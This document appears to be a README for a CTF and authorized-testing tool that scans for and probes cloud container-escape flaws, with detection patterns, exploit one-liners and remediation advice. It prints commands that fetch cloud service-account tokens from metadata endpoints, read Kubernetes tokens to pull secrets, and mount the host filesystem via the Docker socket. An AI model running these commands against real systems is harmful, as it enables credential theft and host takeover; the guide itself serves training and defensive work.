# Cloud Security Testing Guide

## ☁️ Overview

This system provides cloud security testing capabilities inspired by real-world vulnerabilities, including the Google Cloud Shell escape (CVE-2025-47934). It's designed for CTF challenges and authorized security assessments.

## ⚠️ **CRITICAL WARNING**

**ONLY USE IN AUTHORIZED ENVIRONMENTS!**

- ✅ CTF competitions
- ✅ Your own infrastructure
- ✅ Authorized penetration tests
- ✅ Isolated test environments
- ❌ Production systems without authorization
- ❌ Third-party infrastructure
- ❌ Any system you don't own or have explicit permission to test

**Unauthorized access is ILLEGAL under CFAA and similar laws worldwide!**

## 🏗️ Architecture

### Components

```
cloud_security/
├── __init__.py                    # Module initialization
├── container_escape_tester.py     # Active vulnerability testing
└── (integration with finder_39_cloud_escape_detector.py)
```

### Capabilities

1. **Container Escape Detection** (Finder 39)
   - Docker socket exposure
   - Privileged container detection
   - Kubernetes config analysis
   - Service account token hunting

2. **Active Vulnerability Testing** (ContainerEscapeTester)
   - Docker socket exploitation
   - Kubernetes API access
   - Cloud metadata enumeration
   - Privilege escalation paths

## 🚀 Quick Start

### Installation

```bash
pip install -r requirements_automation.txt
```

### Passive Scanning (Safe)

```python
from flag_finders.finder_39_cloud_escape_detector import CloudEscapeDetector

finder = CloudEscapeDetector()
results = finder.scan("kubernetes-config.yaml", file_content)

for result in results:
    print(f"Vulnerability: {result.metadata['escape_vector']}")
    print(f"Flag: {result.flag}")
```

### Active Testing (CTF ONLY!)

```python
from cloud_security.container_escape_tester import ContainerEscapeTester

# WARNING: Only use active_mode in authorized CTF environments!
tester = ContainerEscapeTester()
vulnerabilities = tester.run_all_checks(active_mode=True)

for vuln in vulnerabilities:
    print(f"Severity: {vuln.severity}")
    print(f"Vector: {vuln.escape_vector}")
    if vuln.flag_found:
        print(f"Flag: {vuln.flag_value}")
```

## 🔍 Detection Methods

### 1. Docker Socket Exposure

**What it is**: Exposed `/var/run/docker.sock` allows container escape

**Detection**:
```python
# Passive (Finder 39)
- Scans Dockerfiles, compose files
- Looks for socket mounts
- Checks for privileged flags

# Active (ContainerEscapeTester)
- Tests if socket is accessible
- Attempts to list containers
- Can create privileged container
```

**Example vulnerable config**:
```yaml
# docker-compose.yml
services:
  app:
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock  # VULNERABLE!
```

**CTF Flag Location**: Often in host filesystem or environment

### 2. Privileged Containers

**What it is**: Containers running with `--privileged` have full host access

**Detection**:
```python
# Looks for:
- privileged: true (Compose)
- --privileged flag (Docker run)
- security_opt: privileged
- CAP_SYS_ADMIN capability
```

**Example**:
```yaml
services:
  app:
    privileged: true  # VULNERABLE!
    security_opt:
      - apparmor:unconfined
```

**Exploitation**: Can access host devices, mount host filesystem

### 3. Kubernetes Escape Vectors

**What it is**: Misconfigured K8s pods can escape to host/cluster

**Detection**:
```python
# Checks for:
- hostPath mounts
- privileged security context
- hostNetwork: true
- hostPID: true
- hostIPC: true
- Dangerous volume mounts
```

**Example vulnerable pod**:
```yaml
apiVersion: v1
kind: Pod
spec:
  hostNetwork: true  # VULNERABLE!
  hostPID: true      # VULNERABLE!
  volumes:
    - name: host
      hostPath:
        path: /        # VULNERABLE! Mounts entire host
```

**Common CTF flag locations**:
- `/host/root/.flag`
- `/host/etc/kubernetes/flag.txt`
- Service account tokens
- ConfigMaps/Secrets

### 4. Cloud Metadata Services

**What it is**: Cloud VMs have metadata endpoints with credentials

**Detection**:
```python
# Scans for:
- AWS: http://169.254.169.254/latest/meta-data/
- GCP: http://metadata.google.internal/
- Azure: http://169.254.169.254/metadata/
- Access to IMDSv1 (unprotected)
```

**Example access**:
```bash
# AWS
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# GCP (Google Cloud Shell bug)
curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"
```

**CTF Scenarios**:
- Flags in user-data
- Credentials for next stage
- IAM role names as flags

### 5. Service Account Token Hunting

**What it is**: Kubernetes service accounts have auto-mounted tokens

**Detection**:
```python
# Looks for tokens at:
- /var/run/secrets/kubernetes.io/serviceaccount/token
- /run/secrets/kubernetes.io/serviceaccount/
- References in YAML files
```

**Example exploitation**:
```bash
# Read service account token
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)

# Use token to access K8s API
curl https://kubernetes.default.svc/api/v1/namespaces/default/pods \
  -H "Authorization: Bearer $TOKEN" \
  --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```

**CTF Flags**: Often in secrets accessible via the service account

## 📋 Finder 39: Cloud Escape Detector

### Features

- Passive scanning (safe for all files)
- No active exploitation
- Confidence scoring
- Context extraction

### Usage

```python
from flag_finders.finder_39_cloud_escape_detector import CloudEscapeDetector

finder = CloudEscapeDetector()

# Scan Kubernetes manifest
results = finder.scan("pod.yaml", yaml_content)

# Scan Docker Compose
results = finder.scan("docker-compose.yml", compose_content)

# Scan Dockerfile
results = finder.scan("Dockerfile", dockerfile_content)
```

### Supported File Types

- `.yaml`, `.yml` (Kubernetes, Compose)
- `Dockerfile`, `Containerfile`
- `.json` (K8s, Docker config)
- `.sh`, `.bash` (Container scripts)
- `.env` (Environment files)

### Detection Patterns

```python
ESCAPE_VECTORS = {
    "docker_socket": [
        "/var/run/docker.sock",
        "/run/docker.sock"
    ],
    "privileged": [
        "privileged: true",
        "--privileged",
        "CAP_SYS_ADMIN"
    ],
    "k8s_escape": [
        "hostPath",
        "hostNetwork: true",
        "hostPID: true"
    ],
    "cloud_metadata": [
        "169.254.169.254",
        "metadata.google.internal"
    ],
    "service_account": [
        "/var/run/secrets/kubernetes.io",
        "serviceAccountName"
    ]
}
```

## 🧪 Container Escape Tester

### Active Testing (CTF/Authorized Only!)

```python
from cloud_security.container_escape_tester import ContainerEscapeTester

tester = ContainerEscapeTester()

# Run all checks (passive)
results = tester.run_all_checks(active_mode=False)

# Run all checks (active - CTF ONLY!)
results = tester.run_all_checks(active_mode=True)

# Individual tests
docker_vuln = tester.check_docker_socket(active=True)
k8s_vuln = tester.check_kubernetes_escape(active=True)
metadata_vuln = tester.check_cloud_metadata_access(active=True)
```

### Vulnerability Output

```python
@dataclass
class EscapeVulnerability:
    escape_vector: str           # Type of vulnerability
    severity: str                # critical/high/medium/low
    description: str             # What was found
    evidence: List[str]          # Proof of vulnerability
    flag_found: bool            # Was a flag discovered
    flag_value: Optional[str]   # The flag (if found)
    remediation: str            # How to fix
```

### Safety Features

```python
# Dry-run mode (no exploitation)
tester.run_all_checks(active_mode=False, dry_run=True)

# Timeout protection
tester.set_timeout(30)  # 30 second max per test

# Output to file (for review)
tester.run_all_checks(output_file="scan_results.json")
```

## 🎯 CTF Challenge Examples

### Example 1: Docker Socket Escape

**Challenge**: Container with mounted Docker socket

```yaml
# docker-compose.yml
services:
  ctf-challenge:
    image: challenge:latest
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    environment:
      - FLAG_LOCATION=/host/root/.flag
```

**Solution**:
```bash
# Inside container
docker run -v /:/host alpine cat /host/root/.flag
```

**How our tool finds it**:
```python
finder = CloudEscapeDetector()
results = finder.scan("docker-compose.yml", content)
# Detects socket mount + FLAG_LOCATION env var
```

### Example 2: Privileged Container

**Challenge**: Privileged container with host flag

```dockerfile
# Dockerfile
FROM ubuntu
ENV FLAG="FLAG{priv_escape_123}"
RUN echo "Run me with --privileged"
```

```bash
docker run --privileged -v /:/host challenge
cat /host/root/flag.txt
```

**Detection**:
```python
tester = ContainerEscapeTester()
vuln = tester.check_privileged_mode(active=True)
if vuln.flag_found:
    print(vuln.flag_value)
```

### Example 3: Kubernetes hostPath

**Challenge**: Pod with hostPath mount

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: flag-pod
spec:
  volumes:
    - name: host
      hostPath:
        path: /
  containers:
    - name: app
      volumeMounts:
        - name: host
          mountPath: /host
```

**Solution**:
```bash
kubectl apply -f pod.yaml
kubectl exec flag-pod -- cat /host/root/.flag
```

**Detection**:
```python
finder = CloudEscapeDetector()
results = finder.scan("pod.yaml", content)
# Flags hostPath: / as critical
```

### Example 4: Cloud Metadata (GCP Style)

**Challenge**: Access cloud metadata for flag

```python
# challenge.py
import requests

# This is accessible from CTF container
metadata_url = "http://metadata.google.internal/computeMetadata/v1/instance/attributes/flag"
headers = {"Metadata-Flavor": "Google"}

response = requests.get(metadata_url, headers=headers)
print(f"Flag: {response.text}")
```

**Detection**:
```python
tester = ContainerEscapeTester()
vuln = tester.check_cloud_metadata_access(active=True)
# Attempts to access common metadata endpoints
```

### Example 5: Service Account Token

**Challenge**: Use service account to access secrets

```yaml
apiVersion: v1
kind: Pod
spec:
  serviceAccountName: flag-reader
  # Token auto-mounted to /var/run/secrets/kubernetes.io/serviceaccount/
```

**Solution**:
```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl https://kubernetes.default.svc/api/v1/namespaces/default/secrets/flag-secret \
  -H "Authorization: Bearer $TOKEN" --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```

**Detection**:
```python
vuln = tester.check_service_account_tokens(active=True)
# Locates tokens and tests K8s API access
```

## 📊 Real-World Vulnerabilities

### Google Cloud Shell Escape (CVE-2025-47934)

**Description**: Metadata service accessible from Cloud Shell

**Impact**: Privilege escalation, lateral movement

**Exploitation**:
```bash
# Access service account token
curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"

# Use token for GCP API access
```

**Detection**:
```python
finder.scan_for_cloud_metadata_vulnerabilities()
```

### Docker Escape (Docker Socket)

**Description**: Mounted Docker socket allows container escape

**Real Cases**:
- Tesla Cloud Compromise (2018)
- Watchtower vulnerability
- Jenkins container escapes

**Prevention**:
- Never mount Docker socket unless absolutely necessary
- Use Docker socket proxy with restrictions
- Run containers as non-root

### Kubernetes Privilege Escalation

**Description**: Misconfigured RBAC or hostPath

**Real Cases**:
- Microsoft Exchange Server on AKS
- Various cloud-native security breaches

**Prevention**:
- Pod Security Policies/Standards
- RBAC least privilege
- Network policies

## 🛡️ Remediation

### Docker Socket
```yaml
# ❌ BAD
volumes:
  - /var/run/docker.sock:/var/run/docker.sock

# ✅ GOOD
# Don't mount socket, use Docker API with TLS
# Or use docker-socket-proxy with restrictions
```

### Privileged Containers
```yaml
# ❌ BAD
privileged: true

# ✅ GOOD
security_opt:
  - no-new-privileges:true
cap_drop:
  - ALL
cap_add:
  - NET_BIND_SERVICE  # Only what's needed
```

### Kubernetes hostPath
```yaml
# ❌ BAD
volumes:
  - name: host
    hostPath:
      path: /

# ✅ GOOD
volumes:
  - name: data
    emptyDir: {}  # Or PVC
```

### Cloud Metadata
```yaml
# ✅ GOOD
# Use IMDSv2 (AWS)
# Disable metadata endpoint if not needed
# Use Workload Identity (GCP) / Pod Identity (Azure)
```

## 🧪 Testing

```bash
# Test passive scanning
pytest test_cloud_security.py::test_passive_detection -v

# Test active scanner (mock environment)
pytest test_cloud_security.py::test_active_testing -v

# Integration tests
pytest test_cloud_security.py::test_ctf_scenarios -v
```

## 📚 Resources

### Learning
- [Kubernetes Security](https://kubernetes.io/docs/concepts/security/)
- [Docker Security](https://docs.docker.com/engine/security/)
- [Cloud Security Posture Management](https://www.wiz.io/academy/dspm)

### Tools
- **kube-bench**: K8s CIS benchmark
- **kubescape**: K8s security scanner
- **trivy**: Container vulnerability scanner
- **docker-bench-security**: Docker security audit

### CVEs
- CVE-2025-47934 (Google Cloud Shell)
- CVE-2022-0811 (Kubernetes privilege escalation)
- CVE-2020-15257 (containerd)

## 🤝 Contributing

Add new detection patterns:

```python
# In finder_39_cloud_escape_detector.py
ESCAPE_VECTORS["new_vector"] = [
    "pattern1",
    "pattern2"
]
```

Add active tests:

```python
# In container_escape_tester.py
def check_new_vector(self, active=False):
    # Your test logic
    pass
```

## ⚖️ Legal Disclaimer

This tool is provided for:
- Educational purposes
- Authorized security testing
- CTF competitions
- Security research on owned systems

**THE AUTHORS ARE NOT RESPONSIBLE FOR MISUSE!**

Always obtain written authorization before testing systems you don't own.

---

**Secure The Cloud! ☁️🔒**
